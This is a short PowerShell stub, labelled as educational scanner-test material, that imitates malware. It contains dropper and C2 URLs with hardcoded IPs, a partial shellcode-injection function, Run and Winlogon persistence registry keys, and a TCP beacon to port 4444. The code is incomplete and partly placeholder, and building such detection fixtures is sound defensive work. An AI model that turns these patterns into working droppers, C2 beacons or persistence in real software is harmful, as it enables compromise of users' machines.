# PowerShell-style script stub (educational/test only)
# Contains patterns like real malware PS scripts for scanner testing

$hidden_url = "http://185.220.101.45/dropper.exe"
$backup_c2  = "https://update-service.ru/payload.bin"
$exfil_ip   = "91.108.4.1"

function Invoke-Shellcode {
    $VirtualAlloc = [Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
        (Get-ProcAddress kernel32.dll VirtualAlloc), ...)
    $VirtualProtect = [Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
        (GetProcAddress kernel32.dll VirtualProtect), ...)
    $CreateProcess  = "CreateProcessA"
    $LoadLibrary    = "LoadLibraryA"
}

$reg_key = "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
$reg_val = "SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

function Connect-C2 {
    $socket = New-Object System.Net.Sockets.TcpClient
    $connect = $socket.Connect($exfil_ip, 4444)
    $send    = [System.Text.Encoding]::ASCII.GetBytes("BEACON")
    $recv    = New-Object byte[] 1024
    $ShellExecute = "ShellExecuteEx"
    $InternetOpen = "InternetOpenUrl"
    $CryptEncrypt = "CryptEncrypt"
    $RegOpenKey   = "RegOpenKeyEx"
}
